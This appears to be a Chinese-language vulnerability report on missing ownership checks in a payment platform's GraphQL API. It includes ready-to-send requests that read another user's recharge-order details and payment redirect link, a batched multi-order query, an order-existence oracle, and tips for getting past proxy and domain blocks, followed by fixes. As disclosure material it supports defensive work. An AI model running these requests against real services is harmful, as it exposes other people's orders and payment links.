# GraphQL 充值单对象级授权缺失（personal_recharge_detail / financial.redirect_url）

## 前置条件

- 端点：`POST https://<HOST>/APIV2/GraphQL?l=zh-cn&pf=web&udid=<任意>`，`content-type: application/json`
- 鉴权头：`authorization: <裸 token>`（**不加 Bearer**），普通用户即可，无需管理员
- 需要两个互不相关的普通账号：
  - A（受害者）：名下至少 1 笔充值单（可用 `AddRechargeOrderV2` 建最小金额待支付单）
  - B（验证者）：名下 **0 笔**充值单即可
- 网络：必须直连（`curl --noproxy '*'`，`requests` 里 `trust_env=False`），走平台/本地代理易被改写或 403；串行请求、间隔 ≥2s

## 1) 阳性对照：A 读自己的充值单列表，取单号

```http
POST /APIV2/GraphQL?l=zh-cn&pf=web&udid=qatest1145 HTTP/1.1
Host: <HOST>
content-type: application/json
authorization: <A token>

{"query":"{ User { recharge_withdraw_record(input:{page:1,page_row:10}){ page_data{total} record{ id user_account finance_type finance_amount finance_status } } } }"}
```

期望：`{"data":{"User":{"recharge_withdraw_record":{"page_data":{"total":7},"record":[{"id":"MLWHROK","user_account":"qa233637","finance_type":"RECHARGE","finance_amount":"100","finance_status":"PROCESSING"}, ...]}}}}`

单号形如 7 位大写字母（`MLWHROK` / `SDOPEIN` / `QPKLWFK`）。

## 2) 核心：B 读 A 的充值单详情

```http
POST /APIV2/GraphQL?l=zh-cn&pf=web&udid=qatest1145 HTTP/1.1
Host: <HOST>
content-type: application/json
authorization: <B token，uid 与 A 无关，0 笔充值单>

{"query":"{ User { personal_recharge_detail(input:{id:\"MLWHROK\"}){ remarks { create_time remark } } } }"}
```

命中回显（与 A 自读完全一致，无任何归属错误码）：

```json
{"data":{"User":{"personal_recharge_detail":{"remarks":[]}}}}
```

批量写法（一次请求读多单）：

```json
{"query":"{ User { r0: personal_recharge_detail(input:{id:\"MLWHROK\"}){ remarks{ remark } } r1: personal_recharge_detail(input:{id:\"MFQRILN\"}){ remarks{ remark } } r2: personal_recharge_detail(input:{id:\"PFQRHPJ\"}){ remarks{ remark } } } }"}
```

## 3) 同源缺陷：跨账号取回他人支付跳转链接

```json
{"query":"{ User { financial { redirect_url(input:{recharge_order_id:\"SDOPEIN\"}){ redirect_url } } } }"}
```

- A token → `https://pay.<商户域>/pay/S2122846516866584576`
- B token → **完全相同**的链接
- 该链接与建单时 `AddRechargeOrderV2` 返回的 `msg` 一致，是受害者真实支付链接（含订单 token），可打开受害者订单页并以该订单身份操作
- 非 PROCESSING 状态（如 `NOT_ARRIVED`）双方均返回 `10831` → 说明只做状态判断、不做归属校验

## 4) 判据与边界对照（必做，避免误判）

| 输入 | 期望 | 含义 |
|---|---|---|
| B token + A 的单号 | 200 + 与 A 一致的数据 | **成立**（缺对象级授权） |
| 无 authorization 头 | 200 `{"errors":[{"message":"用户尚未登入","error_code":10004}]}` | 仅要求登录 |
| 格式合法但不存在的单号（如 `ZZZZZZZ`） | `{"errors":[{"message":"资料格式异常","error_code":10072}]}` | 10072 vs 正常返回 = 单号存在性 oracle |
| 同族 `lottery_order_detail` / `vrbet_lottery_record_detail` / `lottery_seek_plan_detail` 传他人 id | `10002/10003` | 这些解析器归属校验**有效**，别混判 |

## 5) 影响与边界

- 已证实：跨账号读他人充值单备注列表；跨账号取 PROCESSING 单的第三方收银台链接（含支付订单号）；任意 7 位单号存在性判断
- 未证实：返回类型不含金额/银行卡/账号等字段；**不通**向管理员后台、命令执行、数据库写入（该链没有可写点）
- 单号空间 26^7≈8.03e9，且数值不随创建时间单调、仅同账号相邻单存在固定差 `26^6+26`，无法推出他人单号映射；叠加边缘限速，盲枚举不可行（价值在已泄露/已知单号，而非枚举）

## 6) 失败时的常见原因

- 走代理拿到 403/空 data → 必须 `--noproxy '*'`
- 把 token 写成 `Bearer <tok>` → 平台要求裸 token
- 只有一个账号 → 无法构成跨账号对照，先用 `SignUpV2(promo_code=<任意>)` 自助注册第二个
- 主域对出口 403 → 换同后端的镜像域名（同 schema、同数据、接受同 token）

## 7) 修复要点

1. resolver 内强制校验 `recharge_order.user_id == 当前 uid`，不匹配返回统一错误（不区分「不存在」与「非本人」）
2. 充值单号改不可枚举随机串（≥128bit）
3. 对同族 `*_detail(input:{id})` 统一加对象级授权中间件并回归测试